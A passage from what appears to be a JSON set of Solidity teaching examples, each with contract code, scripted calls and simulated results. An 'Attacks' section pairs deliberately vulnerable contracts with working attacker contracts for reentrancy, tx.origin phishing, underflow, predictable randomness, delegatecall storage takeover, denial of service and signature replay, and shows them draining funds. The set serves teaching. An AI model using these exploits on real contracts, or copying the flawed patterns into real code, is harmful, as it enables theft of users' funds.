  "out": "Asha: deploy Attendance\n   ok, 216232 gas\nBela: Attendance.here(1)\n   ok, 45516 gas\nChirag: Attendance.here(1)\n   ok, 45516 gas\nBela: Attendance.here(2)\n   ok, 28416 gas\nBela: Attendance.days_(Bela)\n   free, gives 2\n"
 },
 {
  "id": "s-piggy",
  "group": "Money",
  "name": "A piggy bank",
  "note": "payable lets a function take money. receive() is called when money comes without any text.",
  "code": "contract PiggyBank {\n    address payable public owner = payable(msg.sender);\n    uint public goal;\n\n    constructor(uint g) { goal = g; }\n\n    receive() external payable { }\n\n    function smash() public {\n        require(msg.sender == owner, \"Not yours\");\n        require(address(this).balance >= goal, \"Not full yet\");\n        (bool ok, ) = owner.call{value: address(this).balance}(\"\");\n        require(ok, \"Sending failed\");\n    }\n}\n",
  "input": "Asha: deploy PiggyBank(5 ether)\nAsha: send PiggyBank value 3\nAsha: PiggyBank.smash()\nBela: send PiggyBank value 2\nAsha: PiggyBank.smash()\n",
  "out": "Asha: deploy PiggyBank(5 ether)\n   ok, 361456 gas\nAsha: send PiggyBank value 3\n   ok, 21055 gas, Asha -3 ether, PiggyBank +3 ether\nAsha: PiggyBank.smash()\n   FAILED: Not full yet\nBela: send PiggyBank value 2\n   ok, 21055 gas, PiggyBank +2 ether, Bela -2 ether\nAsha: PiggyBank.smash()\n   ok, 32721 gas, Asha +5 ether, PiggyBank -5 ether\n"
 },
 {
  "id": "s-loop",
  "group": "Money",
  "name": "What does a loop cost?",
  "note": "Compare the gas of the three calls. A loop over a list that grows will one day be too expensive.",
  "code": "contract Adder {\n    uint public total;\n\n    function slow(uint n) public {\n        for (uint i = 1; i <= n; i++) total += i;\n    }\n\n    function better(uint n) public {\n        uint t = total;\n        for (uint i = 1; i <= n; i++) t += i;\n        total = t;\n    }\n\n    function best(uint n) public { total += n * (n + 1) / 2; }\n}\n",
  "input": "Asha: deploy Adder\nAsha: Adder.slow(20)\nAsha: Adder.better(20)\nAsha: Adder.best(20)\n",
  "out": "Asha: deploy Adder\n   ok, 246276 gas\nAsha: Adder.slow(20)\n   ok, 55205 gas\nAsha: Adder.better(20)\n   ok, 33923 gas\nAsha: Adder.best(20)\n   ok, 27426 gas\n"
 },
 {
  "id": "s-inherit",
  "group": "Money",
  "name": "Inheritance and an interface",
  "note": "Shape is only a promise. Total works with every contract that keeps it.",
  "code": "interface Shape { function area() external view returns (uint); }\n\nabstract contract Named { string public name; constructor(string memory n) { name = n; } }\n\ncontract Square is Shape, Named {\n    uint a;\n    constructor(uint x) Named(\"square\") { a = x; }\n    function area() public view override returns (uint) { return a * a; }\n}\n\ncontract Rectangle is Shape, Named {\n    uint a; uint b;\n    constructor(uint x, uint y) Named(\"rectangle\") { a = x; b = y; }\n    function area() public view override returns (uint) { return a * b; }\n}\n\ncontract Total {\n    function sum(Shape x, Shape y) public view returns (uint) { return x.area() + y.area(); }\n}\n",
  "input": "Asha: deploy Square(4)\nAsha: deploy Rectangle(3, 5)\nAsha: deploy Total\nAsha: Total.sum(Square, Rectangle)\n",
  "out": "Asha: deploy Square(4)\n   ok, 269776 gas\nAsha: deploy Rectangle(3, 5)\n   ok, 292675 gas\nAsha: deploy Total\n   ok, 223200 gas\nAsha: Total.sum(Square, Rectangle)\n   free, gives 31\n"
 },
 {
  "id": "s-token",
  "group": "Applications",
  "name": "A token as in ERC-20",
  "note": "A token is only a table: who has how much. approve lets somebody else take a part.",
  "code": "contract Token {\n    string public name = \"Campus Coin\";\n    string public symbol = \"CAMP\";\n    uint8 public decimals = 0;\n    uint public totalSupply;\n    mapping(address => uint) public balanceOf;\n    mapping(address => mapping(address => uint)) public allowance;\n\n    event Transfer(address indexed from, address indexed to, uint value);\n    event Approval(address indexed owner, address indexed spender, uint value);\n\n    constructor(uint supply) {\n        totalSupply = supply;\n        balanceOf[msg.sender] = supply;\n        emit Transfer(address(0), msg.sender, supply);\n    }\n\n    function transfer(address to, uint value) public returns (bool) {\n        move(msg.sender, to, value);\n        return true;\n    }\n\n    function approve(address spender, uint value) public returns (bool) {\n        allowance[msg.sender][spender] = value;\n        emit Approval(msg.sender, spender, value);\n        return true;\n    }\n\n    function transferFrom(address from, address to, uint value) public returns (bool) {\n        require(allowance[from][msg.sender] >= value, \"Not allowed\");\n        allowance[from][msg.sender] -= value;\n        move(from, to, value);\n        return true;\n    }\n\n    function move(address from, address to, uint value) internal {\n        require(balanceOf[from] >= value, \"Not enough\");\n        balanceOf[from] -= value;\n        balanceOf[to] += value;\n        emit Transfer(from, to, value);\n    }\n}\n",
  "input": "Asha: deploy Token(1000)\nAsha: Token.transfer(Bela, 200)\nBela: Token.approve(Shop, 50)\nShop: Token.transferFrom(Bela, Shop, 30)\nShop: Token.transferFrom(Bela, Shop, 30)\nAsha: Token.balanceOf(Bela)\n",
  "out": "Asha: deploy Token(1000)\n   ok, 826347 gas\nAsha: Token.transfer(Bela, 200)\n   ok, 52355 gas, gives true\nBela: Token.approve(Shop, 50)\n   ok, 46650 gas, gives true\nShop: Token.transferFrom(Bela, Shop, 30)\n   ok, 58627 gas, gives true\nShop: Token.transferFrom(Bela, Shop, 30)\n   FAILED: Not allowed\nAsha: Token.balanceOf(Bela)\n   free, gives 170\n"
 },
 {
  "id": "s-vote",
  "group": "Applications",
  "name": "An election for the class",
  "note": "One vote for each registered student. Everybody can count again.",
  "code": "contract Election {\n    address public chair = msg.sender;\n    string[] public names;\n    uint[] public votes;\n    mapping(address => bool) public may;\n    mapping(address => bool) public voted;\n    bool public open = true;\n\n    constructor(string[] memory n) { names = n; votes = new uint[](n.length); }\n\n    function register(address student) public {\n        require(msg.sender == chair, \"Only the chair\");\n        may[student] = true;\n    }\n\n    function vote(uint i) public {\n        require(open, \"The election is over\");\n        require(may[msg.sender], \"You are not registered\");\n        require(!voted[msg.sender], \"You have already voted\");\n        voted[msg.sender] = true;\n        votes[i]++;\n    }\n\n    function close() public { require(msg.sender == chair, \"Only the chair\"); open = false; }\n\n    function winner() public view returns (string memory) {\n        require(!open, \"Still open\");\n        uint best = 0;\n        for (uint i = 1; i < votes.length; i++) if (votes[i] > votes[best]) best = i;\n        return names[best];\n    }\n}\n",
  "input": "Asha: deploy Election([\"Divya\", \"Farid\"])\nAsha: Election.register(Bela)\nAsha: Election.register(Chirag)\nBela: Election.vote(1)\nBela: Election.vote(1)\nMallory: Election.vote(0)\nChirag: Election.vote(1)\nAsha: Election.close()\nBela: Election.winner()\n",
  "out": "Asha: deploy Election([\"Divya\", \"Farid\"])\n   ok, 956095 gas\nAsha: Election.register(Bela)\n   ok, 46348 gas\nAsha: Election.register(Chirag)\n   ok, 46348 gas\nBela: Election.vote(1)\n   ok, 72924 gas\nBela: Election.vote(1)\n   FAILED: You have already voted\nMallory: Election.vote(0)\n   FAILED: You are not registered\nChirag: Election.vote(1)\n   ok, 55824 gas\nAsha: Election.close()\n   ok, 23663 gas\nBela: Election.winner()\n   free, gives \"Farid\"\n"
 },
 {
  "id": "s-certificate",
  "group": "Applications",
  "name": "Degree certificates that can't be forged",
  "note": "Only the hash of the certificate is stored, never the names or marks. One changed letter gives another hash.",
  "code": "contract Certificates {\n    address public college = msg.sender;\n    struct Entry { uint64 time; bool revoked; }\n    mapping(bytes32 => Entry) entries;\n    event Issued(bytes32 indexed hash);\n\n    function issue(bytes32 hash) public {\n        require(msg.sender == college, \"Only the college\");\n        require(entries[hash].time == 0, \"Already there\");\n        entries[hash].time = uint64(block.timestamp);\n        emit Issued(hash);\n    }\n\n    function revoke(bytes32 hash) public {\n        require(msg.sender == college, \"Only the college\");\n        entries[hash].revoked = true;\n    }\n\n    function check(bytes32 hash) public view returns (string memory) {\n        Entry memory e = entries[hash];\n        if (e.time == 0) return \"unknown\";\n        return e.revoked ? \"revoked\" : \"genuine\";\n    }\n}\n",
  "input": "Asha: deploy Certificates\nAsha: Certificates.issue(hash(\"Bela Rao, B.Tech CSE, 8.4, 2026\"))\nShop: Certificates.check(hash(\"Bela Rao, B.Tech CSE, 8.4, 2026\"))\nShop: Certificates.check(hash(\"Bela Rao, B.Tech CSE, 9.4, 2026\"))\nMallory: Certificates.issue(hash(\"Mallory, B.Tech CSE, 9.9, 2026\"))\n",
  "out": "Asha: deploy Certificates\n   ok, 443784 gas\nAsha: Certificates.issue(hash(\"Bela Rao, B.Tech CSE, 8.4, 2026\"))\n   ok, 47756 gas\nShop: Certificates.check(hash(\"Bela Rao, B.Tech CSE, 8.4, 2026\"))\n   free, gives \"genuine\"\nShop: Certificates.check(hash(\"Bela Rao, B.Tech CSE, 9.4, 2026\"))\n   free, gives \"unknown\"\nMallory: Certificates.issue(hash(\"Mallory, B.Tech CSE, 9.9, 2026\"))\n   FAILED: Only the college\n"
 },
 {
  "id": "s-medical",
  "group": "Applications",
  "name": "Medical records with permission",
  "note": "The record itself stays outside. The chain keeps its hash and the list of who may read it.",
  "code": "contract Records {\n    struct Record { bytes32 hash; address doctor; uint time; }\n    mapping(address => Record[]) list;\n    mapping(address => mapping(address => bool)) public allowed;\n    event Read(address indexed patient, address indexed reader);\n\n    modifier may(address patient) {\n        require(msg.sender == patient || allowed[patient][msg.sender], \"The patient has not allowed it\");\n        _;\n    }\n\n    function allow(address who, bool yes) public { allowed[msg.sender][who] = yes; }\n\n    function add(address patient, bytes32 hash) public may(patient) {\n        list[patient].push(Record(hash, msg.sender, block.timestamp));\n    }\n\n    function count(address patient) public view may(patient) returns (uint) { return list[patient].length; }\n\n    function read(address patient, uint i) public may(patient) returns (bytes32) {\n        emit Read(patient, msg.sender);\n        return list[patient][i].hash;\n    }\n}\n",
  "input": "Asha: deploy Records\nBela: Records.allow(Doctor, true)\nDoctor: Records.add(Bela, hash(\"blood test 27 Dec\"))\nMallory: Records.count(Bela)\nDoctor: Records.count(Bela)\nBela: Records.allow(Doctor, false)\nDoctor: Records.read(Bela, 0)\n",
  "out": "Asha: deploy Records\n   ok, 617940 gas\nBela: Records.allow(Doctor, true)\n   ok, 44560 gas\nDoctor: Records.add(Bela, hash(\"blood test 27 Dec\"))\n   ok, 113799 gas\nMallory: Records.count(Bela)\n   FAILED: The patient has not allowed it\nDoctor: Records.count(Bela)\n   free, gives 1\nBela: Records.allow(Doctor, false)\n   ok, 22648 gas\nDoctor: Records.read(Bela, 0)\n   FAILED: The patient has not allowed it\n"
 },
 {
  "id": "s-dns",
  "group": "Applications",
  "name": "Names instead of numbers",
  "note": "A small register of domain names. Whoever comes first owns the name for a year.",
  "code": "contract Names {\n    struct Name { address owner; uint until; string ip; }\n    mapping(string => Name) names;\n    uint public constant FEE = 1 ether;\n\n    function register(string memory name) public payable {\n        require(msg.value == FEE, \"The fee is 1 ether\");\n        require(names[name].until < block.timestamp, \"Taken\");\n        names[name] = Name(msg.sender, block.timestamp + 365 days, \"\");\n    }\n\n    function point(string memory name, string memory ip) public {\n        require(names[name].owner == msg.sender, \"Not your name\");\n        names[name].ip = ip;\n    }\n\n    function lookUp(string memory name) public view returns (string memory) {\n        require(names[name].until >= block.timestamp, \"Unknown or expired\");\n        return names[name].ip;\n    }\n}\n",
  "input": "Asha: deploy Names\nBela: Names.register(\"bela.lab\") value 1\nMallory: Names.register(\"bela.lab\") value 1\nBela: Names.point(\"bela.lab\", \"10.0.0.7\")\nChirag: Names.lookUp(\"bela.lab\")\ntime +400 days\nChirag: Names.lookUp(\"bela.lab\")\n",
  "out": "Asha: deploy Names\n   ok, 739950 gas\nBela: Names.register(\"bela.lab\") value 1\n   ok, 70737 gas, Names +1 ether, Bela -1 ether\nMallory: Names.register(\"bela.lab\") value 1\n   FAILED: Taken\nBela: Names.point(\"bela.lab\", \"10.0.0.7\")\n   ok, 49342 gas\nChirag: Names.lookUp(\"bela.lab\")\n   free, gives \"10.0.0.7\"\ntime +400 days\nChirag: Names.lookUp(\"bela.lab\")\n   FAILED: Unknown or expired\n"
 },
 {
  "id": "s-crowd",
  "group": "Applications",
  "name": "Crowdfunding with a promise",
  "note": "If the goal is missed, everybody gets the money back. Nobody has to trust the starter.",
  "code": "contract Crowd {\n    address public starter = msg.sender;\n    uint public goal; uint public end; uint public sum;\n    mapping(address => uint) public given;\n\n    constructor(uint g, uint days_) { goal = g; end = block.timestamp + days_ * 1 days; }\n\n    function give() public payable {\n        require(block.timestamp < end, \"Too late\");\n        given[msg.sender] += msg.value;\n        sum += msg.value;\n    }\n\n    function take() public {\n        require(msg.sender == starter && block.timestamp >= end && sum >= goal, \"Not possible\");\n        (bool ok, ) = starter.call{value: address(this).balance}(\"\");\n        require(ok);\n    }\n\n    function back() public {\n        require(block.timestamp >= end && sum < goal, \"Not possible\");\n        uint x = given[msg.sender];\n        given[msg.sender] = 0;\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n    }\n}\n",
  "input": "Asha: deploy Crowd(10 ether, 7)\nBela: Crowd.give() value 4\nChirag: Crowd.give() value 3\nBela: Crowd.back()\ntime +8 days\nAsha: Crowd.take()\nBela: Crowd.back()\nChirag: Crowd.back()\n",
  "out": "Asha: deploy Crowd(10 ether, 7)\n   ok, 552680 gas\nBela: Crowd.give() value 4\n   ok, 68034 gas, Crowd +4 ether, Bela -4 ether\nChirag: Crowd.give() value 3\n   ok, 50934 gas, Crowd +3 ether, Chirag -3 ether\nBela: Crowd.back()\n   FAILED: Not possible\ntime +8 days\nAsha: Crowd.take()\n   FAILED: Not possible\nBela: Crowd.back()\n   ok, 35065 gas, Crowd -4 ether, Bela +4 ether\nChirag: Crowd.back()\n   ok, 35065 gas, Crowd -3 ether, Chirag +3 ether\n"
 },
 {
  "id": "s-auction",
  "group": "Applications",
  "name": "An auction with withdrawal",
  "note": "Who is outbid fetches the money. The contract never sends by itself: that would be dangerous.",
  "code": "contract Auction {\n    address payable public seller = payable(msg.sender);\n    uint public end = block.timestamp + 1 hours;\n    address public best; uint public bid_;\n    mapping(address => uint) public owed;\n\n    function bid() public payable {\n        require(block.timestamp < end, \"Over\");\n        require(msg.value > bid_, \"Too low\");\n        if (best != address(0)) owed[best] += bid_;\n        best = msg.sender;\n        bid_ = msg.value;\n    }\n\n    function withdraw() public {\n        uint x = owed[msg.sender];\n        owed[msg.sender] = 0;\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n    }\n\n    function finish() public {\n        require(block.timestamp >= end, \"Still running\");\n        uint x = bid_;\n        bid_ = 0;\n        (bool ok, ) = seller.call{value: x}(\"\");\n        require(ok);\n    }\n}\n",
  "input": "Asha: deploy Auction\nBela: Auction.bid() value 2\nChirag: Auction.bid() value 5\nBela: Auction.bid() value 4\nBela: Auction.withdraw()\ntime +1 hours\nAsha: Auction.finish()\n",
  "out": "Asha: deploy Auction\n   ok, 580382 gas\nBela: Auction.bid() value 2\n   ok, 67819 gas, Auction +2 ether, Bela -2 ether\nChirag: Auction.bid() value 5\n   ok, 56253 gas, Auction +5 ether, Chirag -5 ether\nBela: Auction.bid() value 4\n   FAILED: Too low\nBela: Auction.withdraw()\n   ok, 28776 gas, Auction -2 ether, Bela +2 ether\ntime +1 hours\nAsha: Auction.finish()\n   ok, 32817 gas, Asha +5 ether, Auction -5 ether\n"
 },
 {
  "id": "s-escrow",
  "group": "Applications",
  "name": "Buying with an arbiter",
  "note": "The money waits in the contract. Two of the three must agree.",
  "code": "contract Escrow {\n    address public buyer = msg.sender; address payable public seller; address public judge;\n    mapping(address => uint) said; bool public done;\n\n    constructor(address payable s, address j) payable { seller = s; judge = j; }\n\n    function toSeller() public { decide(1); }\n    function toBuyer() public { decide(2); }\n\n    function decide(uint v) internal {\n        require(!done, \"Finished\");\n        require(msg.sender == buyer || msg.sender == seller || msg.sender == judge, \"Not involved\");\n        said[msg.sender] = v;\n        uint n;\n        if (said[buyer] == v) n++;\n        if (said[seller] == v) n++;\n        if (said[judge] == v) n++;\n        if (n >= 2) {\n            done = true;\n            (bool ok, ) = (v == 1 ? address(seller) : buyer).call{value: address(this).balance}(\"\");\n            require(ok);\n        }\n    }\n}\n",
  "input": "Bela: deploy Escrow(Shop, Asha) value 6\nShop: Escrow.toSeller()\nBela: Escrow.toBuyer()\nAsha: Escrow.toSeller()\nBela: Escrow.toBuyer()\n",
  "out": "Bela: deploy Escrow(Shop, Asha) value 6\n   ok, 579911 gas, Bela -6 ether, Escrow +6 ether\nShop: Escrow.toSeller()\n   ok, 57196 gas\nBela: Escrow.toBuyer()\n   ok, 57017 gas\nAsha: Escrow.toSeller()\n   ok, 87421 gas, Shop +6 ether, Escrow -6 ether\nBela: Escrow.toBuyer()\n   FAILED: Finished\n"
 },
 {
  "id": "s-multisig",
  "group": "Applications",
  "name": "Two keys for one safe",
  "note": "One stolen key is not enough.",
  "code": "contract Safe {\n    address[3] public owners;\n    struct Plan { address payable to; uint value; uint yes; bool done; }\n    Plan[] public plans;\n    mapping(uint => mapping(address => bool)) public agreed;\n\n    constructor(address a, address b, address c) payable { owners = [a, b, c]; }\n\n    modifier onlyOwners() {\n        require(msg.sender == owners[0] || msg.sender == owners[1] || msg.sender == owners[2], \"No owner\");\n        _;\n    }\n\n    function propose(address payable to, uint value) public onlyOwners returns (uint) {\n        plans.push(Plan(to, value, 0, false));\n        agree(plans.length - 1);\n        return plans.length - 1;\n    }\n\n    function agree(uint i) public onlyOwners {\n        require(!agreed[i][msg.sender], \"Already agreed\");\n        agreed[i][msg.sender] = true;\n        Plan storage p = plans[i];\n        p.yes++;\n        if (p.yes >= 2 && !p.done) {\n            p.done = true;\n            (bool ok, ) = p.to.call{value: p.value}(\"\");\n            require(ok, \"Sending failed\");\n        }\n    }\n}\n",
  "input": "Asha: deploy Safe(Asha, Bela, Chirag) value 10\nAsha: Safe.propose(Shop, 4 ether)\nAsha: Safe.agree(0)\nMallory: Safe.agree(0)\nBela: Safe.agree(0)\n",
  "out": "Asha: deploy Safe(Asha, Bela, Chirag) value 10\n   ok, 854269 gas, Asha -10 ether, Safe +10 ether\nAsha: Safe.propose(Shop, 4 ether)\n   ok, 139939 gas, gives 0\nAsha: Safe.agree(0)\n   FAILED: Already agreed\nMallory: Safe.agree(0)\n   FAILED: No owner\nBela: Safe.agree(0)\n   ok, 92408 gas, Safe -4 ether, Shop +4 ether\n"
 },
 {
  "id": "s-supply",
  "group": "Applications",
  "name": "The way of a parcel",
  "note": "Each hand-over is signed by the one who gives and confirmed by the one who takes.",
  "code": "contract Parcel {\n    address public holder = msg.sender; address public next;\n    string[] public places;\n\n    function pass(address to) public { require(msg.sender == holder, \"You don't have it\"); next = to; }\n\n    function take(string memory place) public {\n        require(msg.sender == next, \"Not for you\");\n        holder = msg.sender;\n        next = address(0);\n        places.push(place);\n    }\n\n    function stops() public view returns (uint) { return places.length; }\n}\n",
  "input": "Farmer: deploy Parcel\nFarmer: Parcel.pass(Driver)\nDriver: Parcel.take(\"Jabalpur, market\")\nMallory: Parcel.take(\"my garage\")\nDriver: Parcel.pass(Shop)\nShop: Parcel.take(\"Bhopal, shop\")\nShop: Parcel.places(1)\n",
  "out": "Farmer: deploy Parcel\n   ok, 700351 gas\nFarmer: Parcel.pass(Driver)\n   ok, 46237 gas\nDriver: Parcel.take(\"Jabalpur, market\")\n   ok, 73065 gas\nMallory: Parcel.take(\"my garage\")\n   FAILED: Not for you\nDriver: Parcel.pass(Shop)\n   ok, 46237 gas\nShop: Parcel.take(\"Bhopal, shop\")\n   ok, 55917 gas\nShop: Parcel.places(1)\n   free, gives \"Bhopal, shop\"\n"
 },
 {
  "id": "s-hyper",
  "group": "Applications",
  "name": "A permissioned register",
  "note": "As in Hyperledger: known members with roles. Here the roles are kept by a contract.",
  "code": "contract Register {\n    enum Role { None, Reader, Clerk, Admin }\n    mapping(address => Role) public role;\n    mapping(string => string) data;\n    event Changed(string key, address by);\n\n    constructor() { role[msg.sender] = Role.Admin; }\n\n    modifier atLeast(Role r) { require(uint(role[msg.sender]) >= uint(r), \"Your role is too low\"); _; }\n\n    function give(address who, Role r) public atLeast(Role.Admin) { role[who] = r; }\n    function put(string memory key, string memory value) public atLeast(Role.Clerk) { data[key] = value; emit Changed(key, msg.sender); }\n    function get(string memory key) public view atLeast(Role.Reader) returns (string memory) { return data[key]; }\n}\n",
  "input": "Asha: deploy Register\nAsha: Register.give(Bela, 2)\nAsha: Register.give(Chirag, 1)\nBela: Register.put(\"room 12\", \"computer lab\")\nChirag: Register.get(\"room 12\")\nChirag: Register.put(\"room 12\", \"cafe\")\nMallory: Register.get(\"room 12\")\n",
  "out": "Asha: deploy Register\n   ok, 771162 gas\nAsha: Register.give(Bela, 2)\n   ok, 46748 gas\nAsha: Register.give(Chirag, 1)\n   ok, 46748 gas\nBela: Register.put(\"room 12\", \"computer lab\")\n   ok, 51455 gas\nChirag: Register.get(\"room 12\")\n   free, gives \"computer lab\"\nChirag: Register.put(\"room 12\", \"cafe\")\n   FAILED: Your role is too low\nMallory: Register.get(\"room 12\")\n   FAILED: Your role is too low\n"
 },
 {
  "id": "x-reenter",
  "group": "Attacks",
  "name": "Reentrancy: the bank pays again and again",
  "note": "The money goes out before the balance is set to 0. The thief's contract calls back in the middle.",
  "code": "contract Bank {\n    mapping(address => uint) public balance;\n\n    function deposit() public payable { balance[msg.sender] += msg.value; }\n\n    function withdraw() public {\n        uint x = balance[msg.sender];\n        require(x > 0, \"Nothing there\");\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n        balance[msg.sender] = 0;\n    }\n}\n\ncontract Thief {\n    Bank bank; address me = msg.sender;\n    constructor(Bank b) { bank = b; }\n\n    function attack() public payable {\n        bank.deposit{value: msg.value}();\n        bank.withdraw();\n        (bool ok, ) = me.call{value: address(this).balance}(\"\");\n        require(ok);\n    }\n\n    receive() external payable {\n        if (address(bank).balance >= 1 ether) bank.withdraw();\n    }\n}\n",
  "input": "Asha: deploy Bank\nBela: Bank.deposit() value 5\nChirag: Bank.deposit() value 3\nMallory: deploy Thief(Bank)\nMallory: Thief.attack() value 1\n",
  "out": "Asha: deploy Bank\n   ok, 286801 gas\nBela: Bank.deposit() value 5\n   ok, 43579 gas, Bank +5 ether, Bela -5 ether\nChirag: Bank.deposit() value 3\n   ok, 43579 gas, Bank +3 ether, Chirag -3 ether\nMallory: deploy Thief(Bank)\n   ok, 268593 gas\nMallory: Thief.attack() value 1\n   ok, 120575 gas, Bank -8 ether, Mallory +8 ether\n"
 },
 {
  "id": "x-reenter-safe",
  "group": "Attacks",
  "name": "The same bank, repaired",
  "note": "First change the balance, then send. This order is called checks, effects, interactions.",
  "code": "contract Bank {\n    mapping(address => uint) public balance;\n\n    function deposit() public payable { balance[msg.sender] += msg.value; }\n\n    function withdraw() public {\n        uint x = balance[msg.sender];\n        require(x > 0, \"Nothing there\");\n        balance[msg.sender] = 0;\n        (bool ok, ) = msg.sender.call{value: x}(\"\");\n        require(ok);\n    }\n}\n\ncontract Thief {\n    Bank bank; address me = msg.sender;\n    constructor(Bank b) { bank = b; }\n\n    function attack() public payable {\n        bank.deposit{value: msg.value}();\n        bank.withdraw();\n        (bool ok, ) = me.call{value: address(this).balance}(\"\");\n        require(ok);\n    }\n\n    receive() external payable {\n        if (address(bank).balance >= 1 ether) bank.withdraw();\n    }\n}\n",
  "input": "Asha: deploy Bank\nBela: Bank.deposit() value 5\nMallory: deploy Thief(Bank)\nMallory: Thief.attack() value 1\nBela: Bank.withdraw()\n",
  "out": "Asha: deploy Bank\n   ok, 286801 gas\nBela: Bank.deposit() value 5\n   ok, 43579 gas, Bank +5 ether, Bela -5 ether\nMallory: deploy Thief(Bank)\n   ok, 268593 gas\nMallory: Thief.attack() value 1\n   FAILED: The call was taken back without a reason.\nBela: Bank.withdraw()\n   ok, 28707 gas, Bank -5 ether, Bela +5 ether\n"
 },
 {
  "id": "x-origin",
  "group": "Attacks",
  "name": "tx.origin asks the wrong person",
  "note": "Asha only presses a button of a game. The game empties her wallet.",
  "code": "contract Wallet {\n    address owner = msg.sender;\n    constructor() payable { }\n\n    function pay(address payable to, uint value) public {\n        require(tx.origin == owner, \"Not the owner\");\n        (bool ok, ) = to.call{value: value}(\"\");\n        require(ok);\n    }\n}\n\ncontract Game {\n    Wallet wallet; address payable boss = payable(msg.sender);\n    constructor(Wallet w) { wallet = w; }\n    function play() public { wallet.pay(boss, address(wallet).balance); }\n}\n",
  "input": "Asha: deploy Wallet value 20\nMallory: deploy Game(Wallet)\nMallory: Wallet.pay(Mallory, 1 ether)\nAsha: Game.play()\n",
  "out": "Asha: deploy Wallet value 20\n   ok, 244194 gas, Asha -20 ether, Wallet +20 ether\nMallory: deploy Game(Wallet)\n   ok, 203168 gas\nMallory: Wallet.pay(Mallory, 1 ether)\n   FAILED: Not the owner\nAsha: Game.play()\n   ok, 41202 gas, Wallet -20 ether, Mallory +20 ether\n"
 },
 {
  "id": "x-overflow",
  "group": "Attacks",
  "name": "0 minus 1 is a very large number",
  "note": "unchecked switches the check off, as it was in versions before 0.8.",
  "code": "contract OldToken {\n    mapping(address => uint) public balanceOf;\n    constructor() { balanceOf[msg.sender] = 1000; }\n\n    function transfer(address to, uint value) public {\n        unchecked {\n            require(balanceOf[msg.sender] - value >= 0, \"Not enough\");\n            balanceOf[msg.sender] -= value;\n            balanceOf[to] += value;\n        }\n    }\n}\n",
  "input": "Asha: deploy OldToken\nMallory: OldToken.transfer(Bela, 1)\nMallory: OldToken.balanceOf(Mallory)\n",
  "out": "Asha: deploy OldToken\n   ok, 269540 gas\nMallory: OldToken.transfer(Bela, 1)\n   ok, 66845 gas\nMallory: OldToken.balanceOf(Mallory)\n   free, gives 115792089237316195423570985008687907853269984665640564039457584007913129639935\n"
 },
 {
  "id": "x-random",
  "group": "Attacks",
  "name": "A random number that everybody can calculate",
  "note": "Time and block number are known to every contract in the same block.",
  "code": "contract Lottery {\n    constructor() payable { }\n\n    function play(uint guess) public payable {\n        require(msg.value == 1 ether, \"1 ether\");\n        if (guess == uint(keccak256(abi.encodePacked(block.timestamp, block.number))) % 100) {\n            (bool ok, ) = msg.sender.call{value: address(this).balance}(\"\");\n            require(ok);\n        }\n    }\n}\n\ncontract Cheat {\n    address me = msg.sender;\n    function win(Lottery l) public payable {\n        uint n = uint(keccak256(abi.encodePacked(block.timestamp, block.number))) % 100;\n        l.play{value: 1 ether}(n);\n        (bool ok, ) = me.call{value: address(this).balance}(\"\");\n        require(ok);\n    }\n    receive() external payable { }\n}\n",
  "input": "Asha: deploy Lottery value 30\nBela: Lottery.play(7) value 1\nMallory: deploy Cheat\nMallory: Cheat.win(Lottery) value 1\n",
  "out": "Asha: deploy Lottery value 30\n   ok, 229248 gas, Asha -30 ether, Lottery +30 ether\nBela: Lottery.play(7) value 1\n   ok, 22242 gas, Lottery +1 ether, Bela -1 ether\nMallory: deploy Cheat\n   ok, 266824 gas\nMallory: Cheat.win(Lottery) value 1\n   ok, 49657 gas, Lottery -31 ether, Mallory +31 ether\n"
 },
 {
  "id": "x-delegate",
  "group": "Attacks",
  "name": "delegatecall writes into your storage",
  "note": "The code of the library runs with the storage of the wallet. Its first variable is the owner.",
  "code": "contract Library {\n    uint public counter;\n    function count(uint n) public { counter = n; }\n}\n\ncontract Wallet {\n    address public owner = msg.sender;\n    address lib;\n    constructor(address l) payable { lib = l; }\n\n    function count(uint n) public {\n        (bool ok, ) = lib.delegatecall(abi.encodeWithSignature(\"count(uint256)\", n));\n        require(ok);\n    }\n\n    function empty() public {\n        require(msg.sender == owner, \"Not the owner\");\n        (bool ok, ) = msg.sender.call{value: address(this).balance}(\"\");\n        require(ok);\n    }\n}\n",
  "input": "Asha: deploy Library\nAsha: deploy Wallet(Library) value 12\nMallory: Wallet.empty()\nMallory: Wallet.count(number(Mallory))\nMallory: Wallet.empty()\n",
  "out": "Asha: deploy Library\n   ok, 117035 gas\nAsha: deploy Wallet(Library) value 12\n   ok, 378315 gas, Asha -12 ether, Wallet +12 ether\nMallory: Wallet.empty()\n   FAILED: Not the owner\nMallory: Wallet.count(number(Mallory))\n   ok, 32618 gas\nMallory: Wallet.empty()\n   ok, 30502 gas, Wallet -12 ether, Mallory +12 ether\n"
 },
 {
  "id": "x-king",
  "group": "Attacks",
  "name": "A receiver that says no",
  "note": "The next king has to pay the old one. The old one refuses, and the game stands still for ever.",
  "code": "contract King {\n    address public king; uint public price;\n\n    function claim() public payable {\n        require(msg.value > price, \"Too low\");\n        if (king != address(0)) {\n            (bool ok, ) = king.call{value: price}(\"\");\n            require(ok, \"The old king could not be paid\");\n        }\n        king = msg.sender;\n        price = msg.value;\n    }\n}\n\ncontract Stubborn {\n    function claim(King k) public payable { k.claim{value: msg.value}(); }\n}\n",
  "input": "Asha: deploy King\nBela: King.claim() value 1\nMallory: deploy Stubborn\nMallory: Stubborn.claim(King) value 2\nChirag: King.claim() value 50\n",
  "out": "Asha: deploy King\n   ok, 289689 gas\nBela: King.claim() value 1\n   ok, 65628 gas, King +1 ether, Bela -1 ether\nMallory: deploy Stubborn\n   ok, 132183 gas\nMallory: Stubborn.claim(King) value 2\n   ok, 51621 gas, King +1 ether, Bela +1 ether, Mallory -2 ether\nChirag: King.claim() value 50\n   FAILED: The old king could not be paid\n"
 },
 {
  "id": "x-replay",
  "group": "Attacks",
  "name": "One signature, used twice",
  "note": "Asha signed one cheque. Without a running number it can be cashed again.",
  "code": "contract Cheque {\n    address owner = msg.sender;\n    constructor() payable { }\n\n    function cash(address payable to, uint value, uint8 v, bytes32 r, bytes32 s) public {\n        bytes32 h = keccak256(abi.encodePacked(to, value));\n        require(ecrecover(h, v, r, s) == owner, \"Wrong signature\");\n        (bool ok, ) = to.call{value: value}(\"\");\n        require(ok);\n    }\n}\n",
